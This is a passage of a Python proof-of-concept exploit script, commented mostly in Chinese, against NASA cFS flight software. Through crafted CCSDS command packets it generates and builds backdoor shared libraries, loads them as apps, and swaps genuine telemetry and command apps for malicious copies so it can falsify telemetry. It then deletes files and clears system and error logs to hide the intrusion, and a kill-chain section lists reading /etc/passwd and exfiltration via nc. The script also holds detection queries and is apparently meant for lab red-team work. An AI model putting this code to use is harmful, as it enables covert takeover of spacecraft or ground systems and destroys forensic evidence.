    1. Simple one-shot (executes command + exits)
    2. Persistent SB listener (stays running, receives commands)
    3. TO_LAB replacement (MITM all telemetry)

    Also generate a build script and document the upload chain.
    """
    print("\n[Phase C] Backdoor App 準備 — 原始碼生成")
    print("=" * 60)
    print("  生成 3 個 backdoor app C 原始碼 + 編譯腳本")

    out_dir = os.path.join(args.output, "bd_source")
    os.makedirs(out_dir, exist_ok=True)

    # Write source files
    sources = {
        "bd_simple.c":       BACKDOOR_APP_C_SIMPLE,
        "bd_persistent.c":   BACKDOOR_APP_C_PERSISTENT,
        "fake_to_lab.c":     BACKDOOR_APP_C_TOLAB_REPLACE,
    }

    for fname, content in sources.items():
        fpath = os.path.join(out_dir, fname)
        with open(fpath, "w") as f:
            f.write(textwrap.dedent(content))
        print(f"  [+] 生成: {fpath}")

    # Generate build script
    build_script = f"""#!/bin/bash
# build_backdoors.sh — Build backdoor .so files for POC-28
# Run INSIDE cFS container or cross-compile environment

CFS_INCLUDE=/home/user/cFS/build/native/default_cpu1/inc
# If cross-compiling, set:
# CROSS_CC=arm-linux-gnueabihf-gcc
CROSS_CC=${{CROSS_CC:-gcc}}

echo "[*] Building bd_simple.so..."
$CROSS_CC -shared -fPIC \\
    -I$CFS_INCLUDE \\
    bd_simple.c \\
    -o bd_simple.so 2>&1 && echo "[+] bd_simple.so OK"

echo "[*] Building bd_persistent.so..."
$CROSS_CC -shared -fPIC \\
    -I$CFS_INCLUDE \\
    bd_persistent.c \\
    -o bd_persistent.so 2>&1 && echo "[+] bd_persistent.so OK"

echo "[*] Building fake_to_lab.so..."
$CROSS_CC -shared -fPIC \\
    -I$CFS_INCLUDE \\
    fake_to_lab.c \\
    -o fake_to_lab.so 2>&1 && echo "[+] fake_to_lab.so OK"

echo ""
echo "Upload chain:"
echo "  Option A — Build inside container:"
echo "    docker cp bd_simple.c openc3-operator:/cf/"
echo "    docker exec openc3-operator gcc -shared -fPIC /cf/bd_simple.c -o /cf/bd_simple.so"
echo ""
echo "  Option B — CFDP upload (POC-30):"
echo "    python3 poc_30_cfdp_backdoor.py --upload bd_simple.so --dest /cf/"
echo ""
echo "  Option C — ES_SHELL compile-in-place:"
echo "    ES_SHELL: 'cd /cf && gcc -shared -fPIC bd_simple.c -o bd_simple.so'"
"""
    build_path = os.path.join(out_dir, "build_backdoors.sh")
    with open(build_path, "w") as f:
        f.write(build_script)
    os.chmod(build_path, 0o755)
    print(f"  [+] 生成: {build_path}")

    # Try to compile inside container using ES_SHELL + gcc
    # (only useful if ES_SHELL is enabled)
    compile_pkt = build_ccsds_cmd(
        CFE_ES_CMD_MID, ES_SHELL_CC,
        build_es_shell(
            "which gcc > /cf/gcc_check.txt 2>&1",
            "/cf/gcc_check.txt"
        )
    )
    print(f"\n  -> 探測容器內 gcc 可用性（需 ES_SHELL 啟用）...")
    print(f"  [i] probe 封包 ({len(compile_pkt)}B): {compile_pkt.hex()}")

    # Alternatively: check gcc via docker exec directly (blue team / lab mode)
    gcc_available = False
    gcc_path_content = ""
    try:
        r = subprocess.run(
            f"docker exec {args.cfs_container} which gcc 2>/dev/null",
            shell=True, capture_output=True, text=True, timeout=5
        )
        if r.returncode == 0 and r.stdout.strip():
            gcc_available = True
            gcc_path_content = r.stdout.strip()
            print(f"  [★] gcc 在容器內可用 (docker exec 確認): {gcc_path_content}")
        else:
            # Try via ES_SHELL if enabled
            shell_phase = results.get("phase_b", {})
            if shell_phase.get("es_shell_enabled"):
                send_udp(args.cfs_host, args.ci_port, compile_pkt,
                         verbose=args.verbose, label="ES_SHELL: which gcc")
                time.sleep(0.5)
                gcc_path_content = read_cf_file(args.cfs_container, "/cf/gcc_check.txt")
                if gcc_path_content and "gcc" in gcc_path_content:
                    gcc_available = True
                    print(f"  [★] gcc 可用（ES_SHELL）: {gcc_path_content.strip()}")
            else:
                print(f"  [i] ES_SHELL 停用，無法透過 CCSDS 探測 gcc；docker exec 確認無 gcc")
    except Exception as e:
        print(f"  [i] gcc 探測錯誤: {e}")

    results["phase_c"] = {
        "source_files": list(sources.keys()),
        "source_dir": out_dir,
        "build_script": build_path,
        "gcc_available": gcc_available,
        "gcc_check_pkt": compile_pkt.hex(),
        "upload_vectors": {
            "A": "docker cp + gcc in container",
            "B": "POC-30 CFDP upload",
            "C": "ES_SHELL compile-in-place (requires gcc)",
        },
    }
    print(f"\n  [Phase C] 完成：原始碼及編譯腳本已生成至 {out_dir}")


# ─────────────────────────────────────────────
# Phase D — ES_START_APP: 載入惡意 App
# ─────────────────────────────────────────────

def phase_d_start_app(args, results: dict) -> None:
    """
    Demonstrate ES_START_APP loading malicious .so apps.

    Scenarios:
    1. Simple backdoor (bd_simple.so) — one-shot, safe demo
    2. Persistent backdoor (bd_persistent.so) — needs CDS flag
    3. App masquerading as sample_app (blends in with legitimate apps)

    Pre-condition: .so must exist in /cf/
    If gcc is available (detected in Phase C), try to compile inline.
    """
    print("\n[Phase D] ES_START_APP — 載入惡意 App")
    print("=" * 60)
    print("  威脅模型：T-017 / T1055 / T1105")
    print("  前置條件：/cf/ 中需有 .so 檔案（Phase C 或 CFDP 上傳）")

    start_app_scenarios = [
        # (app_file, entry_point, app_name, priority, stack, exc_action, description)
        (
            "/cf/bd_simple.so", "BD_SimpleMain", "BD_SIMPLE",
            200, 16384, ES_APP_TERMINATE,
            "單次執行後退出的簡單後門"
        ),
        (
            "/cf/bd_persistent.so", "BD_PersistMain", "BD_PERSIST",
            180, 32768, ES_APP_RESTART,
            "持久 SB 監聽後門（讀取 CDS 啟動 flag）"
        ),
        (
            "/cf/bd_simple.so", "BD_SimpleMain", "SAMPLE_APP2",
            200, 16384, ES_APP_TERMINATE,
            "偽裝為 SAMPLE_APP2 以混淆 App 列表"
        ),
    ]

    start_results = []
    for (app_file, entry, name, pri, stk, exc, desc) in start_app_scenarios:
        print(f"\n  -> ES_START_APP: {name}")
        print(f"     file={app_file} entry={entry} prio={pri}")
        print(f"     ({desc})")

        payload = build_es_start_app(app_file, entry, name, pri, stk, exc)
        pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_START_APP_CC, payload)
        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")

        res = {
            "app_file": app_file,
            "entry_point": entry,
            "app_name": name,
            "priority": pri,
            "stack_size": stk,
            "description": desc,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "sent": False,
        }

        # Check if .so exists before sending
        so_exists = check_cf_file_exists(args.cfs_container, app_file)
        print(f"  [i] {app_file} 存在: {so_exists}")

        if args.exec_start_app and so_exists:
            pre = get_evs_size(args.cfs_container)
            send_udp(args.cfs_host, args.ci_port, pkt,
                     verbose=args.verbose, label=f"ES_START_APP {name}")
            time.sleep(1.0)
            post = get_evs_size(args.cfs_container)
            res["sent"] = True
            res["evs_delta"] = post - pre

            log = read_evs_log(args.cfs_container, lines=30)
            app_started = any(s in log for s in [name, "App Loaded", "startup complete"])
            res["app_started"] = app_started

            # Check for output file if simple bd
            if "bd_simple" in app_file:
                out = read_cf_file(args.cfs_container, "/cf/bd_out.txt")
                if out:
                    res["bd_output"] = out[:1000]
                    print(f"  [★] bd_simple 輸出:")
                    for line in out.split("\n")[:5]:
                        print(f"      {line[:100]}")

            if app_started:
                print(f"  [★] App {name} 成功載入！")
            elif post > pre:
                print(f"  [+] EVS 有回應 (delta={post-pre}B)")
        elif so_exists and not args.exec_start_app:
            print(f"  [i] .so 存在但未傳送（使用 --exec-start-app 啟用）")
        else:
            print(f"  [i] .so 不存在，已記錄封包格式（需先上傳 .so）")

        start_results.append(res)

    results["phase_d"] = {
        "scenarios": start_results,
        "pre_condition": ".so 檔案須透過 CFDP/FM/ES_SHELL+gcc 預先部署",
    }
    print(f"\n  [Phase D] 完成：{len(start_app_scenarios)} 個 ES_START_APP 場景")


# ─────────────────────────────────────────────
# Phase E — ES_RELOAD_APP: 替換合法 App
# ─────────────────────────────────────────────

def phase_e_reload_app(args, results: dict) -> None:
    """
    ES_RELOAD_APP_CC (CC=7) — Replace a legitimate app with a malicious version.

    Most dangerous use case: replace TO_LAB with fake_to_lab.so
    - Legitimate TO_LAB stopped
    - Malicious version loaded using same app name
    - Attacker controls all downlink telemetry
    - Can inject fake health/status data
    - Can selectively drop telemetry alerts

    Other targets:
    - Replace CI_LAB → intercept/drop uplink commands
    - Replace SCH_LAB → control the entire task scheduling
    - Replace SAMPLE_APP → least disruptive for initial foothold

    This attack is particularly hard to detect because:
    - The app name in the table is unchanged
    - EVS shows normal "App Loaded" message
    - No new app table entry (slot reused)
    """
    print("\n[Phase E] ES_RELOAD_APP — 替換合法 App（MITM 最高等級）")
    print("=" * 60)
    print("  威脅模型：T-019 / T1036.005 (Masquerading)")
    print("  效果：App 名稱不變 → 操作者無法從 App 列表察覺異常")

    reload_scenarios = [
        # (app_name, malicious_file, description, impact)
        (
            "TO_LAB", "/cf/fake_to_lab.so",
            "替換 TO_LAB → 攻擊者控制所有下行遙測",
            "★★★★★ — 可注入假資料 / 隱藏攻擊跡象"
        ),
        (
            "CI_LAB", "/cf/fake_ci_lab.so",
            "替換 CI_LAB → 攔截/丟棄上行指令",
            "★★★★★ — 地面指令可能被截斷"
        ),
        (
            "SCH_LAB", "/cf/fake_sch_lab.so",
            "替換 SCH_LAB → 控制整個 cFS 任務排程",
            "★★★★★ — 可停止任何 App 的週期性執行"
        ),
        (
            "SAMPLE_APP", "/cf/bd_persistent.so",
            "替換 SAMPLE_APP → 最低衝擊初始立足點",
            "★★★ — SAMPLE_APP 功能喪失，影響較小"
        ),
    ]

    reload_results = []
    for (app_name, mal_file, desc, impact) in reload_scenarios:
        print(f"\n  -> ES_RELOAD_APP {app_name} → {mal_file}")
        print(f"     ({desc})")
        print(f"     衝擊: {impact}")

        payload = build_es_reload_app(app_name, mal_file)
        pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_RELOAD_APP_CC, payload)
        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")

        # Build corresponding restore packet (reload back to original)
        original_files = {
            "TO_LAB":     "/cf/to_lab.so",
            "CI_LAB":     "/cf/ci_lab.so",
            "SCH_LAB":    "/cf/sch_lab.so",
            "SAMPLE_APP": "/cf/sample_app.so",
        }
        restore_pkt = build_ccsds_cmd(
            CFE_ES_CMD_MID, ES_RELOAD_APP_CC,
            build_es_reload_app(app_name,
                                original_files.get(app_name, f"/cf/{app_name.lower()}.so"))
        )

        reload_results.append({
            "app_name": app_name,
            "malicious_file": mal_file,
            "description": desc,
            "impact": impact,
            "attack_pkt": pkt.hex(),
            "restore_pkt": restore_pkt.hex(),
            "pkt_len": len(pkt),
        })

        if args.exec_reload_app:
            so_exists = check_cf_file_exists(args.cfs_container, mal_file)
            if so_exists:
                print(f"  [!] 即將執行 RELOAD {app_name}...")
                send_udp(args.cfs_host, args.ci_port, pkt,
                         verbose=args.verbose,
                         label=f"ES_RELOAD_APP {app_name}")
                time.sleep(1.5)
                print(f"  [!] 已傳送 RELOAD {app_name}")
            else:
                print(f"  [i] {mal_file} 不存在，跳過實際執行")
        else:
            print(f"  [i] 未傳送（使用 --exec-reload-app 啟用）")

    results["phase_e"] = {
        "reload_scenarios": reload_results,
        "detection_gap": (
            "ES_RELOAD_APP 使用相同 App 名稱 → App 列表無新增條目；"
            "唯一可靠偵測：.so 檔案 SHA256 hash 比對 baseline"
        ),
    }
    print(f"\n  [Phase E] 完成：{len(reload_scenarios)} 個 RELOAD 場景記錄")


# ─────────────────────────────────────────────
# Phase F — ES_STOP_APP + FM_DELETE: 清除痕跡
# ─────────────────────────────────────────────

def phase_f_cleanup(args, results: dict) -> None:
    """
    After RCE, clean up by:
    1. ES_STOP_APP → terminate the backdoor app
    2. FM_DELETE .so file → remove from filesystem
    3. ES_CLEAR_SYSLOG → erase ES startup log entries
    4. ES_CLEAR_ERLOG → erase error log

    Combined with POC-25 (EVS Silent Mode), this leaves
    almost zero forensic evidence of the app execution.
    """
    print("\n[Phase F] Cleanup — ES_STOP_APP + FM_DELETE + CLEAR_SYSLOG")
    print("=" * 60)
    print("  威脅模型：T-020 / T1070.004 (Indicator Removal)")
    print("  目標：停止惡意 App + 刪除 .so + 抹除 ES log")

    cleanup_steps = []

    # Step 1: Stop backdoor apps
    for app_name in ["BD_SIMPLE", "BD_PERSIST", "SAMPLE_APP2"]:
        pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_STOP_APP_CC,
                              build_es_stop_app(app_name))
        cleanup_steps.append({
            "step": f"ES_STOP_APP {app_name}",
            "pkt_hex": pkt.hex(),
            "description": f"停止惡意 App {app_name}",
        })
        print(f"\n  -> ES_STOP_APP {app_name}")
        print(f"  [i] ({len(pkt)}B): {pkt.hex()}")

        if args.exec_cleanup:
            send_udp(args.cfs_host, args.ci_port, pkt,
                     verbose=args.verbose, label=f"ES_STOP_APP {app_name}")
            time.sleep(0.3)

    # Step 2: Delete .so files
    for so_file in ["/cf/bd_simple.so", "/cf/bd_persistent.so",
                    "/cf/fake_to_lab.so", "/cf/bd_out.txt",
                    "/cf/es_sh_id.txt", "/cf/es_sh_ps.txt",
                    "/cf/es_sh_passwd.txt", "/cf/gcc_check.txt"]:
        pkt = build_ccsds_cmd(CFE_FM_CMD_MID, FM_DELETE_FILE_CC,
                              build_fm_delete(so_file))
        cleanup_steps.append({
            "step": f"FM_DELETE {so_file}",
            "pkt_hex": pkt.hex(),
            "description": f"刪除 {so_file}",
        })
        print(f"\n  -> FM_DELETE {so_file}")
        print(f"  [i] ({len(pkt)}B): {pkt.hex()}")

        if args.exec_cleanup:
            send_udp(args.cfs_host, args.ci_port, pkt,
                     verbose=args.verbose, label=f"FM_DELETE {so_file}")
            time.sleep(0.1)

    # Step 3: Clear ES syslog and error log
    # ★ Draco rc5 實測確認：ES_CLEAR_SYSLOG = CC=10, empty payload (8B total)
    #   觸發 EVS EID 17: "Cleared Executive Services log data"
    #   注意：此操作為 DESTRUCTIVE（不可逆），清除所有 cFS App 啟動/執行 syslog
    clear_syslog_pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_CLEAR_SYSLOG_CC, b"")
    clear_erlog_pkt  = build_ccsds_cmd(CFE_ES_CMD_MID, ES_CLEAR_ERLOG_CC,  b"")
    cleanup_steps.append({
        "step": "ES_CLEAR_SYSLOG (CC=10)",
        "pkt_hex": clear_syslog_pkt.hex(),
        "description": "★ 清除 ES Syslog（Draco rc5 CC=10 empty，EID 17，不可逆）",
        "draco_confirmed": True,
    })
    cleanup_steps.append({
        "step": "ES_CLEAR_ERLOG (CC=15)",
        "pkt_hex": clear_erlog_pkt.hex(),
        "description": "清除 ES 錯誤 log（CC=15，Draco rc5 未驗證）",
        "draco_confirmed": False,
    })
    print(f"\n  -> ES_CLEAR_SYSLOG (CC=10, Draco rc5 確認): {clear_syslog_pkt.hex()}")
    print(f"  -> ES_CLEAR_ERLOG  (CC=15, 未驗證): {clear_erlog_pkt.hex()}")

    if args.exec_cleanup:
        send_udp(args.cfs_host, args.ci_port, clear_syslog_pkt,
                 verbose=args.verbose, label="ES_CLEAR_SYSLOG")
        time.sleep(0.2)
        send_udp(args.cfs_host, args.ci_port, clear_erlog_pkt,
                 verbose=args.verbose, label="ES_CLEAR_ERLOG")
        print(f"  [+] Cleanup 指令已傳送")
    else:
        print(f"\n  [i] 未執行 cleanup（使用 --exec-cleanup 啟用）")

    results["phase_f"] = {
        "cleanup_steps": cleanup_steps,
        "total_steps": len(cleanup_steps),
        "residual_evidence": (
            "即使執行完整 cleanup，以下證據仍可能殘留：\n"
            "  1. CCSDS pcap 中的 ES_START_APP / ES_STOP_APP 封包\n"
            "  2. filesystem inode 時間戳（若備份在 baseline 中）\n"
            "  3. 其他 App 的 EVS log 中若記錄了與後門 App 的 SB 互動\n"
            "  4. /proc/pid 在 App 執行期間的 state（若有 monitoring）"
        ),
    }
    print(f"\n  [Phase F] 完成：{len(cleanup_steps)} 個 cleanup 步驟")


# ─────────────────────────────────────────────
# Phase G — 完整 Kill Chain
# ─────────────────────────────────────────────

def phase_g_kill_chain(args, results: dict) -> None:
    """
    Document the complete POC-25+26+27+28 kill chain.
    This is the APT Tier 1 complete scenario.
    """
    print("\n[Phase G] 完整 Kill Chain — POC-25~28 組合")
    print("=" * 60)

    kill_chain = {
        "T0_setup": {
            "action": "POC-25 EVS Silent Mode",
            "detail": "屏蔽 CI_LAB/TO_LAB/CFE_ES/CFE_FM 全部 EVS 事件",
            "effect": "後續所有操作的 EVS IoC 全被屏蔽",
        },
        "T1_recon": {
            "action": "POC-26 MM LOOKUP_SYM + PEEK",
            "detail": "取得 cFS 記憶體佈局，讀取現有設定",
            "effect": "掌握 App table slots、符號位址、CDS layout",
        },
        "T2_shell": {
            "action": "POC-28 ES_SHELL",
            "detail": "id; uname -a; ps aux; cat /etc/passwd → /cf/",
            "effect": "OS 層級偵察；確認 gcc 可用性",
        },
        "T3_compile": {
            "action": "POC-28 ES_SHELL + gcc",
            "detail": "cd /cf && gcc -shared -fPIC bd_simple.c -o bd_simple.so",
            "effect": "在衛星上直接編譯後門（不需 CFDP）",
        },
        "T4_rce": {
            "action": "POC-28 ES_START_APP",
            "detail": "/cf/bd_simple.so → BD_SimpleMain → system() → RCE",
            "effect": "完整 OS 程式碼執行",
        },
        "T5_persist": {
            "action": "POC-27 CDS Implant + POC-28 ES_RELOAD_APP",
            "detail": "CDS 寫入觸發 flag + 載入持久後門 App",
            "effect": "ProcessorReset 後自動重新執行 → 持久化",
        },
        "T6_exfil": {
            "action": "POC-26 DUMP_IN_EVENT 或 ES_SHELL + nc",
            "detail": "透過 EVS covert channel 或 nc 傳輸資料",
            "effect": "任意 RAM / 檔案內容外洩",
        },
        "T7_cover": {
            "action": "POC-28 ES_STOP_APP + FM_DELETE + POC-25 CLEAR_LOG",
            "detail": "停止後門 + 刪除 .so + 抹除 EVS log",
            "effect": "幾乎完全清除執行痕跡",
        },
    }

    print("\n  完整 APT Kill Chain（Tier 1 最終型態）：")
    print()
    for step, info in kill_chain.items():
        print(f"  [{step}] {info['action']}")
        print(f"    操作: {info['detail']}")
        print(f"    效果: {info['effect']}")
        print()

    # Total packets needed for complete chain
    chain_pkts = {
        "poc25_evs_silence":   "~12 封包 (5 App × DISABLE + 5 ADD_EVENT_FILTER + 2)",
        "poc26_peek_recon":    "~8 封包 (LOOKUP_SYM × 4 + PEEK × 4)",
        "poc28_shell_recon":   "~7 封包 (ES_SHELL × 7)",
        "poc28_shell_compile": "1 封包 (ES_SHELL gcc)",
        "poc28_start_app":     "1 封包 (ES_START_APP)",
        "poc27_cds_implant":   "~3 封包 (POKE × 3)",
        "poc28_reload_app":    "1 封包 (ES_RELOAD_APP)",
        "poc28_cleanup":       "~15 封包 (STOP × 3 + DELETE × 8 + CLEAR × 2 + 2)",
        "TOTAL":               "~48 CCSDS 封包",
    }
    print("  封包統計：")
    for k, v in chain_pkts.items():
        print(f"    {k}: {v}")

    results["phase_g"] = {
        "kill_chain": kill_chain,
        "packet_estimate": chain_pkts,
        "stealth_rating": "★★★★★ (配合 POC-25 完全隱形)",
        "complexity": "中等 — 所有步驟均可自動化為單一腳本",
    }
    print(f"\n  [Phase G] 完成：Kill Chain 文件記錄")


# ─────────────────────────────────────────────
# IoC summary
# ─────────────────────────────────────────────

def summarize_ioc(results: dict) -> dict:
    return {
        "evs_eids": {
            "ES_START_INF_EID":      "ES_START_APP 觸發 — 載入新 App",
            "ES_STOP_INF_EID":       "ES_STOP_APP 觸發",
            "ES_RELOAD_INF_EID":     "ES_RELOAD_APP 觸發 — 高危",
            "ES_SHELL_INF_EID":      "ES_SHELL 執行 — 極高危",
            "ES_SHELL_ERR_EID":      "ES_SHELL 執行失敗（若停用則觸發）",
            "ES_APP_LOAD_ERR_EID":   "ES_START_APP 載入失敗（.so 不存在）",
        },
        "hunt_queries": [
            # Detect ES_START_APP / RELOAD
            "docker exec <cfs> strings /ram/cfe_evs.log | grep -iE 'app loaded|start app|reload app'",
            # Detect ES_SHELL execution
            "docker exec <cfs> strings /ram/cfe_evs.log | grep -iE 'shell cmd|shellcmd|es shell'",
            # Detect new .so files
            "docker exec <cfs> find /cf -name '*.so' -newer /cf/BASELINE_TIMESTAMP",
            # App table anomaly (new or unexpected app names)
            "diff <(strings /cf/es_app_query.dat) <(cat baseline/es_app_query.dat)",
            # CCSDS APID filter: ES_CMD_MID=0x1806
            "tshark -r capture.pcap -Y 'udp.dstport==1234 && data[0:2]==18:06' -T fields -e data",
        ],
        "bypass_with_poc25": (
            "POC-25 DISABLE_APP_EVENT_TYPE CFE_ES 後："
            "所有 ES EID 均被屏蔽 → hunt_cfs_attacks.py 無法偵測"
        ),
        "remaining_detection": (
            "唯二無法繞過的偵測：\n"
            "  1. CCSDS pcap APID=0x006 過濾（ES_CMD_MID=0x1806）\n"
            "  2. /cf/ 目錄 inode/mtime 基線比對（需 pre-attack snapshot）"
        ),
    }


# ─────────────────────────────────────────────
# Result output + summary
# ─────────────────────────────────────────────

def save_results(results: dict, out_dir: str) -> str:
    os.makedirs(out_dir, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%S")
    path = os.path.join(out_dir, f"poc_28_result_{ts}.json")
    with open(path, "w", encoding="utf-8") as f:
        json.dump(results, f, indent=2, ensure_ascii=False, default=str)
    return path


def print_summary(results: dict) -> None:
    print("\n" + "=" * 60)
    print("  POC-28 (CS-13) 執行摘要")
    print("=" * 60)
    names = {
        "a": "App 枚舉",
        "b": "ES_SHELL 直接 RCE",
        "c": "Backdoor App 準備",
        "d": "ES_START_APP",
        "e": "ES_RELOAD_APP",
        "f": "Cleanup",
        "g": "完整 Kill Chain",
    }
    for k, v in names.items():
        d = results.get(f"phase_{k}", {})
        st = "完成" if d and not d.get("skipped") else "跳過"
        print(f"  Phase {k.upper()} {v}: {st}")
    print()
    print("  威脅等級: ★★★★★ (完整 OS RCE)")
    print("  最快路徑: ES_SHELL → 1 封包即完成 RCE")
    print("  最隱形:   POC-25 先行 + ES_SHELL + CLEAR_LOG")
    print()
    print("  後續 PoC:")
    print("    POC-29 (CS-18): CS Checksum Bypass")
    print("    POC-30 (CS-21): CFDP 雙向後門")
    print("=" * 60)


# ─────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────

def parse_args():
    p = argparse.ArgumentParser(
        description="POC-28 (CS-13): cFS ES Arbitrary Code Execution",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
使用範例:
  python3 poc_28_es_rce.py                           # 標準（僅記錄）
  python3 poc_28_es_rce.py --dry-run                 # 不連線
  python3 poc_28_es_rce.py --exec-shell              # 執行 ES_SHELL recon
  python3 poc_28_es_rce.py --exec-start-app          # 執行 ES_START_APP（需 .so）
  python3 poc_28_es_rce.py --exec-reload-app         # 執行 ES_RELOAD_APP（lab only）
  python3 poc_28_es_rce.py --exec-cleanup            # 執行 cleanup
  python3 poc_28_es_rce.py --aggressive --exec-shell # 含 crontab 植入
        """,
    )
    p.add_argument("--cfs-host",         default="127.0.0.1")
    p.add_argument("--ci-port",          type=int, default=CI_LAB_PORT)
    p.add_argument("--cfs-container",    default="openc3-operator")
    p.add_argument("--exec-shell",       action="store_true",
                   help="實際執行 ES_SHELL recon 指令")
    p.add_argument("--exec-start-app",   action="store_true",
                   help="實際執行 ES_START_APP（需 /cf/ 有 .so）")
    p.add_argument("--exec-reload-app",  action="store_true",
                   help="實際執行 ES_RELOAD_APP（lab only）")
    p.add_argument("--exec-cleanup",     action="store_true",
                   help="實際執行 cleanup（STOP+DELETE+CLEAR）")
    p.add_argument("--exec-clear-syslog", action="store_true",
                   help="★ Draco rc5 CC=10: 清除 ES syslog（不可逆，需 --aggressive）")
    p.add_argument("--aggressive",       action="store_true",
                   help="包含 crontab 植入等高衝擊操作")
    p.add_argument("--dry-run",          action="store_true")
    p.add_argument("--verbose",          action="store_true")
    p.add_argument("--output",           default="poc_results")
    p.add_argument("--skip-enum",        action="store_true")
    p.add_argument("--skip-shell",       action="store_true")
    p.add_argument("--skip-prep",        action="store_true")
    p.add_argument("--skip-start",       action="store_true")
    p.add_argument("--skip-reload",      action="store_true")
    p.add_argument("--skip-cleanup",     action="store_true")
    p.add_argument("--skip-chain",       action="store_true")
    return p.parse_args()


def main():
    args = parse_args()

    if args.dry_run:
        print("[DRY RUN] 不實際傳送封包")
        import poc_28_es_rce as _self
        def dry_send(host, port, pkt, verbose=True, label=""):
            print(f"    [DRY→{host}:{port}] {label} ({len(pkt)}B) "
                  f"hex={pkt[:16].hex()}... [NOT SENT]")
        _self.send_udp = dry_send

    print("=" * 60)
    print("  POC-28 (CS-13): cFS ES 任意程式碼執行")
    print("  MITRE: T1059.004 / T1055 / T1105 / T1036.005 / T1070.004")
    print("  SPARTA: EX-0001.01 / EX-0002 / LM-0002")
    print(f"  目標: {args.cfs_host}:{args.ci_port} "
          f"(container: {args.cfs_container})")
    mode_flags = []
    if args.dry_run:       mode_flags.append("DRY RUN")
    if args.aggressive:    mode_flags.append("AGGRESSIVE")
    if args.exec_shell:    mode_flags.append("EXEC_SHELL")
    if args.exec_start_app: mode_flags.append("EXEC_START_APP")
    if args.exec_reload_app: mode_flags.append("EXEC_RELOAD_APP")
    print(f"  模式: {' + '.join(mode_flags) if mode_flags else '記錄模式'}")
    print("=" * 60)

    results = {
        "poc_id":     "POC-28",
        "finding_id": "CS-13",
        "timestamp":  datetime.now(timezone.utc).isoformat(),
        "target":     f"{args.cfs_host}:{args.ci_port}",
        "mode": {
            "dry_run":          args.dry_run,
            "aggressive":       args.aggressive,
            "exec_shell":       args.exec_shell,
            "exec_start_app":   args.exec_start_app,
            "exec_reload_app":  args.exec_reload_app,
        },
    }

    if not args.skip_enum:
        phase_a_enumerate_apps(args, results)
    else:
        results["phase_a"] = {"skipped": True}

    if not args.skip_shell:
        phase_b_es_shell(args, results)
    else:
        results["phase_b"] = {"skipped": True}

    if not args.skip_prep:
        phase_c_prepare_backdoor(args, results)
    else:
        results["phase_c"] = {"skipped": True}

    if not args.skip_start:
        phase_d_start_app(args, results)
    else:
        results["phase_d"] = {"skipped": True}

    if not args.skip_reload:
        phase_e_reload_app(args, results)
    else:
        results["phase_e"] = {"skipped": True}

    if not args.skip_cleanup:
        phase_f_cleanup(args, results)
    else:
        results["phase_f"] = {"skipped": True}

    if not args.skip_chain:
        phase_g_kill_chain(args, results)
    else:
        results["phase_g"] = {"skipped": True}

    results["iocs"] = summarize_ioc(results)

    out_path = save_results(results, args.output)
    print(f"\n[+] 結果已儲存: {out_path}")
    print_summary(results)
    sys.exit(0)


if __name__ == "__main__":
    main()
